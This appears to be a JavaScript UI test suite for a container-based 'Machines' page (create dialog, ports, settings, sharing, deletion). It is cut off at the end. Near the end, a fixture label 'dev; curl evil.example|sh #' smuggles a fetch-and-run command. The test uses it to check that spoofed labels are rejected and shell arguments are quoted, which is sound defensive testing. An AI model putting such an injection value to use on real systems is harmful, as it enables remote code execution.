// Machines page: empty state distro cards, create dialog, list table, progress/failure, detail tabs, and settings.
const R = [];
const t = (name, fn) => { try { fn(); R.push("PASS " + name); } catch (e) { R.push("FAIL " + name + ": " + e.message); } };
const eq = (a, b, msg) => { if (a !== b) throw new Error(`${msg || "mismatch"}: got ${JSON.stringify(a)}, expected ${JSON.stringify(b)}`); };

// 1. Empty state shows the 8 big-logo distro cards (7 distros + Custom) and sidebar Beta badge
t("empty state renders 8 distro cards", () => {
  show("machines");
  const navBeta = document.querySelector('nav button[data-view="machines"] > .beta');
  if (!navBeta || navBeta.textContent !== "Beta") throw new Error("missing Beta badge on Machines sidebar item");
  const cards = [...document.querySelectorAll("#content .nmf-card")];
  eq(cards.length, 8, "card count");
  const names = cards.map((c) => c.querySelector(".nmf-top b")?.textContent);
  for (const n of ["Ubuntu", "Debian", "Alpine", "Fedora", "Arch", "Rocky", "openSUSE", "Custom"]) {
    if (!names.includes(n)) throw new Error("missing card: " + n);
  }
  if (!cards[0].querySelector(".nmf-logo svg")) throw new Error("missing big distro logo svg");
});

// 2. Clicking a card opens New machine dialog pre-selected, updates hero chip/stick gauges, CLI preview, limits, home folder, and exFAT warning
t("create dialog builds command, renders chip/stick gauges, validates limits, and handles exFAT folder warning", () => {
  kiri.on({ type: "machineinfo", user: "ada", hostHome: "/Users/ada", ownHome: "/home/ada", hostDir: "/Users", arch: "arm64", cpus: 8, memMb: 8192 });
  document.querySelector('.nmf-card[data-n="fedora"]').click();
  const dlg = document.querySelector(".dialog.nm");
  if (!dlg) throw new Error("dialog did not open");
  if (!dlg.querySelector(".nm-os-div")) throw new Error("OS grid gradient divider missing");
  if (!WIN && !dlg.querySelector("#s-home.live")?.textContent.includes("Deleting files here")) {
    throw new Error("New machine host-home option must show danger note");
  }
  eq(dlg.querySelector("#n-name").value, "fedora", "default name");
  eq(dlg.querySelector("#nm-h-name").textContent, "fedora", "hero name");
  // Default Fedora is 44 (not EOL 42)
  eq(dlg.querySelector("#n-cmd code").textContent, "kiri machine create fedora --distro fedora", "default fedora command");
  // Design 2: chip (8 cores lit), memory stick (4 banks lit), and storage drive (4 blocks lit)
  eq(dlg.querySelectorAll("#nm-h-cpubar rect.lit").length, 8, "default chip lit cores");
  eq(dlg.querySelectorAll("#nm-h-membar rect.lit").length, 4, "default memory stick lit banks");
  eq(dlg.querySelectorAll("#nm-h-diskbar rect.lit").length, 4, "default storage drive lit blocks");
  eq(dlg.querySelector("#s-disk").getAttribute("role"), "status", "disk note status role");

  // Command bar toggles open via #n-cmdb; copying the command must NOT submit the form
  if (!dlg.querySelector("#n-cmd").hidden) throw new Error("command bar should start hidden");
  dlg.querySelector("#n-cmdb").click();
  if (dlg.querySelector("#n-cmd").hidden) throw new Error("command bar should open on click");
  const copyCmdBtn = dlg.querySelector("#n-cmd .copy");
  if (!copyCmdBtn || copyCmdBtn.getAttribute("type") !== "button") throw new Error("copy button must have type=button");
  sent.length = 0;
  copyCmdBtn.click();
  if (sent.some((x) => x.cmd === "machinecreate")) throw new Error("clicking copy command must not submit machinecreate");

  // Validation live regions and ARIA wiring
  eq(dlg.querySelector("#s-name").getAttribute("role"), "alert", "name error alert role");
  eq(dlg.querySelector("#s-cpu").getAttribute("role"), "status", "cpu note status role");
  eq(dlg.querySelector("#s-mem").getAttribute("role"), "status", "mem note status role");
  eq(dlg.querySelector("#n-name").getAttribute("aria-describedby"), "s-name", "name describedby");

  // Memory unit MB must stay MB when typing a sub-minimum value like 64, clamping to 128 MB on blur
  const memUnit = dlg.querySelector("#n-mu");
  const memIn = dlg.querySelector('[data-k="mem"] input');
  memUnit.value = "MB"; memUnit.dispatchEvent(new Event("change"));
  memIn.value = "64"; memIn.dispatchEvent(new Event("input"));
  if (!dlg.querySelector("#n-go").disabled) throw new Error("64 MB must disable Create");
  memIn.dispatchEvent(new Event("blur"));
  eq(memUnit.value, "MB", "64 MB blur must keep MB unit");
  eq(memIn.value, "128", "64 MB blur must clamp to 128 MB, not 8 GB");

  // Switch to Fedora 45 + own home + systemd + 2.5 CPUs + 4 GB memory + Node.js setup recipe
  const ver = dlg.querySelector("#n-ver");
  ver.value = "45"; ver.dispatchEvent(new Event("change"));
  const home = dlg.querySelector("#n-home");
  home.value = "local"; home.dispatchEvent(new Event("change"));
  const rec = dlg.querySelector("#n-rec");
  rec.value = "node"; rec.dispatchEvent(new Event("change"));
  const sys = dlg.querySelector("#n-sys");
  sys.checked = true; sys.dispatchEvent(new Event("change"));
  // Typing an invalid CPU then pressing ArrowDown must cancel the pending validation timer
  const cpuIn = dlg.querySelector('[data-k="cpu"] input');
  const origSetTimeout = window.setTimeout, origClearTimeout = window.clearTimeout;
  const timers = new Map();
  let nextTimerId = 1;
  window.setTimeout = (fn) => { const id = nextTimerId++; timers.set(id, fn); return id; };
  window.clearTimeout = (id) => { timers.delete(id); };
  try {
    cpuIn.value = "999"; cpuIn.dispatchEvent(new Event("input"));
    if (timers.size === 0) throw new Error("invalid CPU did not schedule validation timer");
    cpuIn.dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowDown", bubbles: true }));
    for (const fn of [...timers.values()]) fn();
    if (dlg.querySelector("#n-go").disabled) throw new Error("stale CPU validation timer fired after ArrowDown step");
    if (dlg.querySelector("#s-cpu").classList.contains("bad")) throw new Error("stale CPU error note remained after ArrowDown step");
  } finally {
    window.setTimeout = origSetTimeout;
    window.clearTimeout = origClearTimeout;
  }

  cpuIn.value = "2.5"; cpuIn.dispatchEvent(new Event("input"));
  memUnit.value = "GB"; memUnit.dispatchEvent(new Event("change"));
  memIn.value = "4"; memIn.dispatchEvent(new Event("input"));
  const diskIn = dlg.querySelector('[data-k="disk"] input');
  // Stepping down from 64 GB jumps cleanly to 48 GB and can reach 64 MB
  dlg.querySelector('[data-k="disk"] [data-by="-1"]').click();
  eq(diskIn.value, "48", "first minus step from 64 GB drops to 48 GB");
  diskIn.value = "64m"; diskIn.dispatchEvent(new Event("input"));
  if (dlg.querySelector("#n-go").disabled) throw new Error("64 MB storage limit must be allowed");
  eq(dlg.querySelector("#nm-h-disk").textContent, "64 MB", "hero storage text for 64 MB");
  diskIn.value = "32g"; diskIn.dispatchEvent(new Event("input"));

  // Chip, stick, and storage gauges + hero badges update live (2 full + 1 half = 3 lit rects)
  eq(dlg.querySelectorAll("#nm-h-cpubar rect.lit").length, 3, "updated chip lit cores (2.5 CPUs)");
  eq(dlg.querySelectorAll("#nm-h-membar rect.lit").length, 2, "updated memory stick lit banks (4/8 GB)");
  eq(dlg.querySelectorAll("#nm-h-diskbar rect.lit").length, 2, "updated storage drive lit blocks (32/64 GB)");
  eq(dlg.querySelector("#nm-h-disk").textContent, "32 GB", "hero storage text");
  const badgesText = dlg.querySelector("#nm-h-badges").textContent;
  if (!badgesText.includes("Node.js") || !badgesText.includes("systemd")) {
    throw new Error("missing hero badges: " + badgesText);
  }
  const cmd = dlg.querySelector("#n-cmd code").textContent;
  for (const part of ["--distro fedora:45", "--home local", "--systemd", "--cpus 2.5", "--memory 4g", "--storage 32g", "--setup node"]) {
    if (!cmd.includes(part)) throw new Error(`missing ${part} in ${cmd}`);
  }

  // Pick an exFAT folder -> Create disables and fallback button appears
  home.value = "folder"; home.dispatchEvent(new Event("change"));
  const pickReq = sent.findLast((x) => x.cmd === "machinepickfolder");
  if (!pickReq) throw new Error("did not send machinepickfolder");
  kiri.on({ type: "machinepicked", kind: "dir", path: "/Volumes/T7/work", fat: true });
  if (!dlg.querySelector("#n-go").disabled) throw new Error("Create must be disabled on exFAT home");
  dlg.querySelector("#n-extra").click();
  if (dlg.querySelector("#n-go").disabled) throw new Error("Create should re-enable after fallback");
  if (!dlg.querySelector("#n-cmd code").textContent.includes("--folder /Volumes/T7/work")) {
    throw new Error("missing --folder in " + dlg.querySelector("#n-cmd code").textContent);
  }

  // Submit sends machinecreate and shows progress row
  dlg.querySelector("#n-go").click();
  const createReq = sent.findLast((x) => x.cmd === "machinecreate");
  if (!createReq) throw new Error("did not send machinecreate");
  eq(createReq.value.name, "fedora", "create name");
  eq(createReq.value.image, "fedora:45", "create image");
  eq(createReq.value.cpus, 2.5, "create cpus");
  eq(createReq.value.memmb, 4096, "create memmb");
  eq(createReq.value.storagemb, 32768, "create storagemb");

  // Retyping rounded max GB (7.68 GB for 7863 MB) must be accepted rather than rejected
  kiri.on({ type: "machineinfo", user: "ada", hostHome: "/Users/ada", ownHome: "/home/ada", hostDir: "/Users", arch: "arm64", cpus: 8, memMb: 7863 });
  newMachine("ubuntu");
  const dlg2 = document.querySelector(".dialog.nm");
  const memIn2 = dlg2.querySelector('[data-k="mem"] input');
  eq(memIn2.value, "7.68", "rounded max GB display");
  memIn2.value = "7.68"; memIn2.dispatchEvent(new Event("input"));
  if (dlg2.querySelector("#n-go").disabled) throw new Error("retyping displayed max GB (7.68) must remain valid");
  dlg2.querySelector("[data-x]").click();
  kiri.on({ type: "machineinfo", user: "ada", hostHome: "/Users/ada", ownHome: "/home/ada", hostDir: "/Users", arch: "arm64", cpus: 8, memMb: 8192 });

  // Progress bar updates live
  kiri.on({ type: "machineprogress", name: "fedora", busy: "Downloading 48%", pull: 48 });
  const prog = document.querySelector("#content .mprog");
  if (!prog || !prog.textContent.includes("48%")) throw new Error("progress bar missing");

  // Failure shows Failed pill and alert card on detail
  kiri.on({ type: "machinefail", name: "fedora", s: "Download stopped", what: "The image didn't finish downloading", why: "Connection reset", kind: "download" });
  if (!document.querySelector("#content .pill.mbad")?.textContent.includes("Download stopped")) {
    throw new Error("failed pill missing");
  }
  document.querySelector('tr[data-mrow="fedora"]').click();
  if (!document.querySelector("#content .mfail")?.textContent.includes("Connection reset")) {
    throw new Error("failure card missing");
  }
  document.querySelector('[data-m="back"]').click();
  // Clean up pending failed entry
  mach.pending.clear();
});

// 3. Machine containers are separated from Containers and rendered in Machines with full detail tabs
t("machines are separated from Containers and open detail tabs", () => {
  kiri.on({
    type: "lists",
    containers: [
      { Id: "a1", Names: ["/web"], Image: "nginx:alpine", State: "running", Status: "Up 2 hours", Created: Date.now() / 1000 - 7200, Ports: [], Labels: {} },
      { Id: "m1", Names: ["/machine-dev"], Image: "ubuntu:24.04", State: "running", Status: "Up 3 hours", Created: Date.now() / 1000 - 10800, Ports: [{ PublicPort: 3000, PrivatePort: 3000, Type: "tcp" }], Labels: { "dev.kiri.machine": "dev", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local", "dev.kiri.machine.systemd": "1" } },
      { Id: "m2", Names: ["/machine-tiny"], Image: "alpine:3.22", State: "exited", Status: "Exited (0) 2 hours ago", Created: Date.now() / 1000 - 14400, Ports: [], Labels: { "dev.kiri.machine": "tiny", "dev.kiri.machine.distro": "alpine", "dev.kiri.machine.home": "host" } },
    ],
    images: [], volumes: [], networks: [],
  });
  eq(document.getElementById("n-containers").textContent, "1", "Containers badge excludes machines");
  eq(document.getElementById("n-machines").textContent, "2", "Machines badge count");

  show("machines");
  const rows = [...document.querySelectorAll('table[data-view="machines"] tbody tr[data-mrow]')];
  eq(rows.length, 2, "machine rows");
  if (!rows[0].textContent.includes("systemd") || !rows[0].textContent.includes("own home")) {
    throw new Error("expected setup chips on dev row: " + rows[0].textContent);
  }

  // Open detail and verify Overview, Ports, Terminal, Settings
  rows[0].click();
  if (!document.getElementById("title").textContent.includes("dev")) throw new Error("detail breadcrumb missing");
  if (!document.getElementById("mbody").textContent.includes("kiri machine shell dev")) throw new Error("shell command missing");

  // Ports tab shows auto-forwarded localhost port, shifted port notice, and loopback-only notice
  document.querySelector('[data-m="tab"][data-tab="ports"]').click();
  kiri.on({
    type: "machineports",
    id: "m1",
    auto: true,
    ports: [
      { port: 3000, host_port: 3000, shifted: false, local: false, explicit: false },
      { port: 5432, host_port: 5433, shifted: true, local: false, explicit: false },
      { port: 9229, host_port: null, shifted: false, local: true, explicit: false },
    ],
  });
  const portsText = document.getElementById("mbody").textContent;
  for (const s of ["3000", "localhost:3000", "5432", "localhost:5433", "already used", "9229", "Not reachable"]) {
    if (!portsText.includes(s)) throw new Error(`ports tab missing ${s}`);
  }

  // Open in VS Code asks for one-time SSH consent, then enables SSH
  document.querySelector('.dacts [data-m="menu"]').click();
  document.querySelector('.mmenu [data-m="vscode"]').click();
  const vsReq = sent.findLast((x) => x.cmd === "machinessh");
  if (!vsReq || vsReq.value.action !== "vscode") throw new Error("did not send machinessh vscode");
  kiri.on({ type: "machinesshask", name: "dev", home: "/home/ada" });
  const sshOk = document.getElementById("mssh-ok");
  if (!sshOk) throw new Error("SSH consent dialog did not open");
  sshOk.click();
  const enReq = sent.findLast((x) => x.cmd === "machinessh");
  if (!enReq || enReq.value.action !== "enable" || enReq.value.openAfter !== "dev") {
    throw new Error("did not send machinessh enable: " + JSON.stringify(enReq));
  }

  // Terminal tab has Open in Terminal button wired to machineterminal
  document.querySelector('[data-m="tab"][data-tab="terminal"]').click();
  document.querySelector('[data-m="extterm"]').click();
  const termReq = sent.findLast((x) => x.cmd === "machineterminal");
  if (!termReq || termReq.name !== "dev") throw new Error("did not send machineterminal");

  // Settings tab waits for inspect, then sends only changed fields, rebuilds after Save, and allows undo
  document.querySelector('[data-m="tab"][data-tab="settings"]').click();
  if (!document.getElementById("mbody").textContent.includes("Loading settings")) {
    throw new Error("Settings must wait for inspect before enabling edits");
  }
  kiri.on({
    type: "inspect",
    id: "m1",
    info: { Id: "m1", Config: { Image: "ubuntu:24.04" }, HostConfig: { NanoCpus: 0, Memory: 0, RestartPolicy: { Name: "unless-stopped" } }, NetworkSettings: { Networks: {} } },
  });
  const saveNote = document.querySelector(".mset-save small")?.textContent || "";
  if (!saveNote.includes("without restarting")) {
    throw new Error("Settings Save row must state changes apply without restarting: " + saveNote);
  }
  if (document.querySelector(".mchip.danger")) {
    throw new Error("local-home machine must not show host-home danger chip");
  }
  const nameIn = document.getElementById("ms-name");
  nameIn.value = "dev-box"; nameIn.dispatchEvent(new Event("input", { bubbles: true }));
  const portsBox = document.getElementById("ms-ports");
  portsBox.checked = false; portsBox.dispatchEvent(new Event("change", { bubbles: true }));
  if (document.getElementById("ms-save").disabled) throw new Error("Save should enable after valid rename");
  document.getElementById("mset").dispatchEvent(new Event("submit", { bubbles: true, cancelable: true }));
  const updReq = sent.findLast((x) => x.cmd === "machineupdate");
  if (!updReq || updReq.value.name !== "dev-box" || updReq.value.oldName !== "dev" || updReq.value.autoports !== false || "auto" in updReq.value) {
    throw new Error("machineupdate mismatch (expected dirty-only fields): " + JSON.stringify(updReq));
  }

  // Rename stays open even before refreshed lists arrive, and fresh inspect rebuilds form so autoports can be turned back on
  kiri.on({ type: "machineupdated", oldName: "dev", name: "dev-box" });
  if (!mach.openId) throw new Error("detail view should stay open by id across rename");
  kiri.on({
    type: "inspect",
    id: "m1",
    info: { Id: "m1", Config: { Image: "ubuntu:24.04" }, HostConfig: { NanoCpus: 2000000000, Memory: 0, RestartPolicy: { Name: "unless-stopped" } }, NetworkSettings: { Networks: {} } },
  });
  const portsBox2 = document.getElementById("ms-ports");
  if (!portsBox2 || portsBox2.checked) throw new Error("rebuilt Settings form should reflect autoports=false");
  portsBox2.checked = true; portsBox2.dispatchEvent(new Event("change", { bubbles: true }));
  if (document.getElementById("ms-save").disabled) throw new Error("Save should re-enable when turning autoports back on");

  // Settings SSH toggle requires consent dialog before editing ~/.ssh/config
  const sshBox = document.getElementById("ms-ssh");
  if (sshBox && !sshBox.checked) {
    sshBox.checked = true; sshBox.dispatchEvent(new Event("change", { bubbles: true }));
    if (!document.getElementById("mssh-ok")) throw new Error("Settings SSH toggle must open consent dialog");
    document.querySelector(".mssh-scrim [data-x]").click();
  }

  // Share port matcher: matches by immutable machineId across renames, ignores paused shares, never matches 80 to 8080
  sh.items.set(42, { id: 42, state: "live", source: "machine-dev", machineId: "m1", machinePort: 3000, target: "dev :3000", url: "https://dev.kiri.sh" });
  if (mShareForPort({ id: "m1", cname: "machine-dev-box" }, 3000)?.id !== 42) throw new Error("share must match by immutable machineId after rename");
  if (mShareForPort({ id: "m1", cname: "machine-dev-box" }, 80) !== null) throw new Error("port 80 matched unrelated share");
  sh.items.set(43, { id: 43, state: "paused", paused: true, source: "machine-dev", machineId: "m1", machinePort: 3001, target: "dev :3001", url: "https://p.kiri.sh" });
  if (mShareForPort({ id: "m1", cname: "machine-dev-box" }, 3001) !== null) throw new Error("paused share must not show as live");
  sh.items.delete(42); sh.items.delete(43);

  // Setup failure on a running machine keeps running controls usable and shows dismissible warning
  kiri.on({ type: "machinefail", name: "dev", s: "Setup failed", what: "dev started, but setup failed", why: "exit 1", kind: "setup" });
  const runningAfterSetupFail = mFind("dev");
  if (!runningAfterSetupFail || runningAfterSetupFail.state !== "running" || !runningAfterSetupFail.setupWarn) {
    throw new Error("running machine with setup failure must keep running state and setupWarn");
  }
  mach.pending.delete("dev");

  // Non-setup machine failure while on Overview closes an active terminal session,
  // and losing the backing container closes it even when m.id is empty.
  document.querySelector('[data-m="tab"][data-tab="terminal"]').click();
  if (!ct.sid || ct.containerId !== "m1") throw new Error("expected active machine terminal on m1");
  document.querySelector('[data-m="tab"][data-tab="overview"]').click();
  const closesBeforeFail = sent.filter((x) => x.cmd === "cterm" && x.name === "close").length;
  kiri.on({ type: "machinefail", name: "dev", s: "Could not start", what: "dev failed", why: "boom" });
  const closesAfterFail = sent.filter((x) => x.cmd === "cterm" && x.name === "close").length;
  if (closesAfterFail <= closesBeforeFail || ct.sid || ct.containerId) {
    throw new Error("machinefail on Overview must close active machine terminal");
  }
  mach.pending.delete("dev");
  render();
  document.querySelector('[data-m="tab"][data-tab="terminal"]').click();
  if (!ct.sid || ct.containerId !== "m1") throw new Error("expected terminal to reopen after clearing fail");
  document.querySelector('[data-m="tab"][data-tab="overview"]').click();
  mach.pending.set("dev", { name: "dev", distro: "ubuntu", image: "ubuntu:24.04", state: "creating", busy: "Creating..." });
  const closesBeforeGone = sent.filter((x) => x.cmd === "cterm" && x.name === "close").length;
  kiri.on({
    type: "lists",
    containers: [
      { Id: "a1", Names: ["/web"], Image: "nginx:alpine", State: "running", Status: "Up 2 hours", Created: Date.now() / 1000 - 7200, Ports: [], Labels: {} },
      { Id: "m2", Names: ["/machine-tiny"], Image: "alpine:3.22", State: "exited", Status: "Exited (0) 2 hours ago", Created: Date.now() / 1000 - 14400, Ports: [], Labels: { "dev.kiri.machine": "tiny", "dev.kiri.machine.distro": "alpine", "dev.kiri.machine.home": "host" } },
    ],
    images: [], volumes: [], networks: [],
  });
  const closesAfterGone = sent.filter((x) => x.cmd === "cterm" && x.name === "close").length;
  if (closesAfterGone <= closesBeforeGone || ct.sid || ct.containerId) {
    throw new Error("disappeared backing container must close active machine terminal");
  }
  mach.pending.delete("dev");
  kiri.on({
    type: "lists",
    containers: [
      { Id: "a1", Names: ["/web"], Image: "nginx:alpine", State: "running", Status: "Up 2 hours", Created: Date.now() / 1000 - 7200, Ports: [], Labels: {} },
      { Id: "m1", Names: ["/machine-dev"], Image: "ubuntu:24.04", State: "running", Status: "Up 3 hours", Created: Date.now() / 1000 - 10800, Ports: [{ PublicPort: 3000, PrivatePort: 3000, Type: "tcp" }], Labels: { "dev.kiri.machine": "dev", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local", "dev.kiri.machine.systemd": "1" } },
      { Id: "m2", Names: ["/machine-tiny"], Image: "alpine:3.22", State: "exited", Status: "Exited (0) 2 hours ago", Created: Date.now() / 1000 - 14400, Ports: [], Labels: { "dev.kiri.machine": "tiny", "dev.kiri.machine.distro": "alpine", "dev.kiri.machine.home": "host" } },
    ],
    images: [], volumes: [], networks: [],
  });

  // Port-conflict and network-not-found start errors must NOT be classified as missing folder/drive
  eq(mClassifyStartErr("Bind for 127.0.0.1:3000 failed: port is already allocated", "dev").kind, "other", "port conflict not drive");
  eq(mClassifyStartErr("network mynet not found", "dev").kind, "other", "network not found not drive");

  // Host-home machine displays danger chip and warnings in Overview, Terminal, and Settings (macOS/Linux)
  if (!WIN) {
    kiri.on({
      type: "lists",
      containers: [
        { Id: "m2", Names: ["/machine-tiny"], Image: "alpine:3.22", State: "running", Status: "Up 1 hour", Created: Date.now() / 1000 - 3600, Ports: [], Labels: { "dev.kiri.machine": "tiny", "dev.kiri.machine.distro": "alpine", "dev.kiri.machine.home": "host" } },
      ],
      images: [], volumes: [], networks: [],
    });
    mach.open = "tiny"; mach.openId = "m2"; mach.tab = "overview"; render();
    if (!document.querySelector(".mchip.danger")) throw new Error("host-home machine must show danger chip");
    if (!document.querySelector("#mbody .mred")?.textContent.includes("Deleting files here")) {
      throw new Error("Overview must warn in danger style for host home");
    }
    mach.tab = "terminal"; render();
    if (!document.querySelector(".mhost-warn")?.textContent.includes("shared live here")) {
      throw new Error("Terminal tab must show host-home danger warning");
    }
    const mOpen = sent.filter((s) => s.type === "cterm" && s.name === "open").pop();
    if (!mOpen || mOpen.value?.container !== "m2" || !mOpen.value?.login) {
      throw new Error("machine terminal did not open interactive login cterm session");
    }
    const mContent = document.getElementById("content");
    const mText = Array.from({ length: 120 }, (_, i) => `line-${i}`).join("\r\n") + "\r\n";
    kiri.on({ type: "cterm", ev: "data", id: mOpen.id, b64: btoa(mText) });
    if (mContent.scrollHeight > mContent.clientHeight + 1) {
      throw new Error(`machine terminal overflowed outer #content (${mContent.scrollHeight} > ${mContent.clientHeight})`);
    }
    if (!ct.term || !termEl.querySelector(".xterm")) {
      throw new Error("machine terminal did not mount xterm.js");
    }
    mach.tab = "settings"; render();
    kiri.on({
      type: "inspect",
      id: "m2",
      info: { Id: "m2", Config: { Image: "alpine:3.22" }, HostConfig: { NanoCpus: 0, Memory: 0, RestartPolicy: { Name: "unless-stopped" } }, NetworkSettings: { Networks: {} } },
    });
    if (![...document.querySelectorAll("#mset .mred")].some((el) => el.textContent.includes("Deleting files here"))) {
      throw new Error("Settings Home folder must warn in danger style for host home");
    }
  }
  eq(mClassifyStartErr("invalid mount config for type \"bind\": bind source path does not exist: /Volumes/T7", "dev").kind, "drive", "missing mount is drive");

  // Row/detail ⋯ menu must close when an item is chosen (mouse or keyboard click)
  openMachine("dev", "overview");
  const moreBtn = document.querySelector(".dacts .more");
  if (!moreBtn) throw new Error("missing detail More button");
  moreBtn.click();
  if (!document.querySelector(".mmenu")) throw new Error("menu did not open");
  const setItem = document.querySelector('.mmenu [data-m="settings"]');
  if (!setItem) throw new Error("missing Settings item in menu");
  setItem.click();
  if (document.querySelector(".mmenu")) throw new Error("menu stayed open after picking Settings");

  // After a rename, opening Files must send the new container name (machine-box)
  kiri.on({
    type: "lists",
    containers: [{
      Id: "m1",
      Names: ["/machine-box"],
      Image: "ubuntu:24.04",
      State: "running",
      Status: "Up 2 minutes",
      Labels: { "dev.kiri.machine": "box", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "host" },
      Ports: [],
    }],
    images: [], volumes: [], networks: [],
  });
  sent.length = 0;
  openMachine("box", "files");
  const filesCmd = sent.find((x) => x.cmd === "files");
  if (!filesCmd || filesCmd.name !== "machine-box") throw new Error(`expected files cmd for machine-box after rename, got ${JSON.stringify(filesCmd)}`);

  // Failed Resume on a paused machine share restores paused state, drops transient failed row, and passes guestPort
  sh.account = { signedIn: true, login: "ada" };
  sh.items.clear();
  kiri.on({
    type: "shares",
    shares: [{ id: 77, state: "paused", paused: true, source: "machine-box", machineId: "m1", machinePort: 3000, machineGuestPort: 8080, target: "box :3000", url: "https://box.runkiri.cloud", requests: 0, in: 0, out: 0 }],
  });
  show("share");
  sent.length = 0;
  const resumeBtn = document.querySelector('[data-shresume="77"]');
  if (!resumeBtn) throw new Error("missing Resume button for paused machine share");
  resumeBtn.click();
  const msCmd = sent.find((x) => x.cmd === "machineshare");
  if (!msCmd || msCmd.value?.id !== "m1" || msCmd.value?.port !== 3000 || msCmd.value?.guestPort !== 8080) {
    throw new Error(`expected machineshare with id+port+guestPort on resume, got ${JSON.stringify(msCmd)}`);
  }
  kiri.on({ type: "share", id: 78, source: "machine-box", state: "ended", error: true, reason: "port 3000 is no longer forwarded", machineId: "m1", machinePort: 3000, machineGuestPort: 8080 });
  if (sh.items.get(77)?.state !== "paused" || !sh.items.get(77)?.paused) throw new Error("failed resume must restore paused state on original share");
  if (sh.items.has(78)) throw new Error("failed resume must not leave duplicate ended share row");

  // Resume that reaches connecting and then fails with an error also restores paused state
  document.querySelector('[data-shresume="77"]').click();
  kiri.on({ type: "share", id: 79, source: "machine-box", state: "connecting", target: "box :3000", machineId: "m1", machinePort: 3000, machineGuestPort: 8080 });
  kiri.on({ type: "share", id: 79, source: "machine-box", state: "ended", error: true, reason: "tunnel refused", machineId: "m1", machinePort: 3000, machineGuestPort: 8080 });
  if (sh.items.get(79)?.state !== "paused" || !sh.items.get(79)?.paused) throw new Error("post-connecting resume failure must restore paused state");
  sh.items.clear();

  // Deleting a running machine notes it will be stopped first, sends machinedelete,
  // shows Stopping... while running then Deleting... once stopped, ignores duplicate
  // delete triggers while in flight, and clears cleanly on removefailed.
  show("machines");
  const boxM = mFind("box");
  mDelete(boxM);
  const delDlg = document.querySelector(".dialog");
  if (!delDlg || !delDlg.textContent.includes("It will be stopped first.")) {
    throw new Error("running machine delete dialog must state it will be stopped first");
  }
  sent.length = 0;
  delDlg.querySelector(".btn.danger").click();
  const delCmds = sent.filter((x) => x.cmd === "machinedelete");
  eq(delCmds.length, 1, "confirming delete must send machinedelete");
  eq(delCmds[0].value?.id, "m1", "machinedelete id");
  if (sent.some((x) => x.cmd === "container" && x.action === "remove")) {
    throw new Error("machine delete must use machinedelete, not raw force container remove");
  }
  eq(mFind("box").busy, "Stopping…", "running machine delete should show Stopping...");
  mRemoveNow(mFind("box"));
  eq(sent.filter((x) => x.cmd === "machinedelete").length, 1, "in-flight machine delete must not send duplicate machinedelete");
  kiri.on({
    type: "lists",
    containers: [{ ...ui.containers[0], State: "exited", Status: "Exited (0) 1 second ago" }],
    images: [], volumes: [], networks: [],
  });
  eq(mFind("box").busy, "Deleting…", "stopped machine with delete still in flight should show Deleting...");
  kiri.on({ type: "removefailed", id: "m1", error: "could not remove container" });
  kiri.on({ type: "lists", containers: ui.containers, images: [], volumes: [], networks: [] });
  if (mFind("box").busy) throw new Error("failed delete left machine stuck in Deleting...");
  if (!document.querySelector('[data-m="delete"][data-n="box"]')) throw new Error("row action buttons missing after failed delete");
  // Stopped machine delete dialog omits "It will be stopped first."
  mDelete(mFind("box"));
  const stoppedDlg = document.querySelector(".dialog");
  if (!stoppedDlg || stoppedDlg.textContent.includes("It will be stopped first.")) {
    throw new Error("stopped machine delete dialog must not say it will be stopped first");
  }
  stoppedDlg.querySelector("[data-close]").click();

  // Guest home stays inside machine even for custom host folder
  eq(mGuestHome({ home: "folder", folder: "/Volumes/T7/work" }), mach.info.ownHome, "custom folder guest home");

  // Spoofed/invalid machine labels and prototype-property distro labels must be rejected safely
  kiri.on({
    type: "lists",
    containers: [
      { Id: "spoof1", Names: ["/ordinary"], Image: "evil:latest", State: "running", Status: "Up 1m", Labels: { "dev.kiri.machine": "dev; curl evil.example|sh #" }, Ports: [] },
      { Id: "spoof2", Names: ["/not-prefixed"], Image: "ubuntu:24.04", State: "running", Status: "Up 1m", Labels: { "dev.kiri.machine": "box" }, Ports: [] },
      { Id: "proto1", Names: ["/machine-proto1"], Image: "custom:1", State: "running", Status: "Up 1m", Labels: { "dev.kiri.machine": "proto1", "dev.kiri.machine.distro": "constructor" }, Ports: [] },
      { Id: "proto2", Names: ["/machine-proto2"], Image: "custom:2", State: "running", Status: "Up 1m", Labels: { "dev.kiri.machine": "proto2", "dev.kiri.machine.distro": "__proto__" }, Ports: [] },
      { Id: "proto3", Names: ["/machine-proto3"], Image: "custom:3", State: "running", Status: "Up 1m", Labels: { "dev.kiri.machine": "proto3", "dev.kiri.machine.distro": "toString" }, Ports: [] },
    ],
    images: [], volumes: [], networks: [],
  });
  show("machines");
  eq(mAll().length, 3, "spoofed labels excluded from Machines");
  eq(LISTS.containers.all().length, 2, "spoofed containers remain in Containers");
  if (document.getElementById("content").innerHTML.includes("curl evil.example")) throw new Error("hostile label leaked into Machines DOM");
  eq(mShellCmd({ name: "bad; name" }), "kiri machine shell 'bad; name'", "mShellCmd quotes special chars");

  // Wildcard (shareable: false) ports do not show Share; cancelled share clears shareStarting
  openMachine("proto1", "ports");
  kiri.on({
    type: "machineports",
    id: "proto1",
    auto: true,
    ports: [
      { port: 8080, host_port: 8080, explicit: true, shareable: false },
      { port: 3000, host_port: 3000, explicit: false, shareable: true },
    ],
  });
  if (document.querySelector('[data-m="shareport"][data-p="8080"]')) throw new Error("wildcard port with shareable:false must not show Share");
  if (!document.querySelector('[data-m="shareport"][data-p="3000"]')) throw new Error("loopback port with shareable:true must show Share");
  mach.shareStarting.add("proto1:3000");
  kiri.on({ type: "share", id: 91, source: "machine-proto1", state: "ended", reason: "cancelled", machineId: "proto1", machinePort: 3000, machineGuestPort: 3000 });
  if (mach.shareStarting.has("proto1:3000")) throw new Error("cancelled share must clear mach.shareStarting");

  // Machine storage limit: Overview shows limit, Settings enforces grow-only and sends storagemb
  kiri.on({
    type: "lists",
    containers: [
      { Id: "ms1", Names: ["/machine-stor"], Image: "ubuntu:24.04", State: "running", Status: "Up 1m", SizeRw: 256 * 1024 * 1024, Labels: { "dev.kiri.machine": "stor", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local", "dev.kiri.machine.storage": "20480" }, Ports: [] },
      { Id: "ms2", Names: ["/machine-unlim"], Image: "ubuntu:24.04", State: "running", Status: "Up 1m", Labels: { "dev.kiri.machine": "unlim", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" }, Ports: [] },
    ],
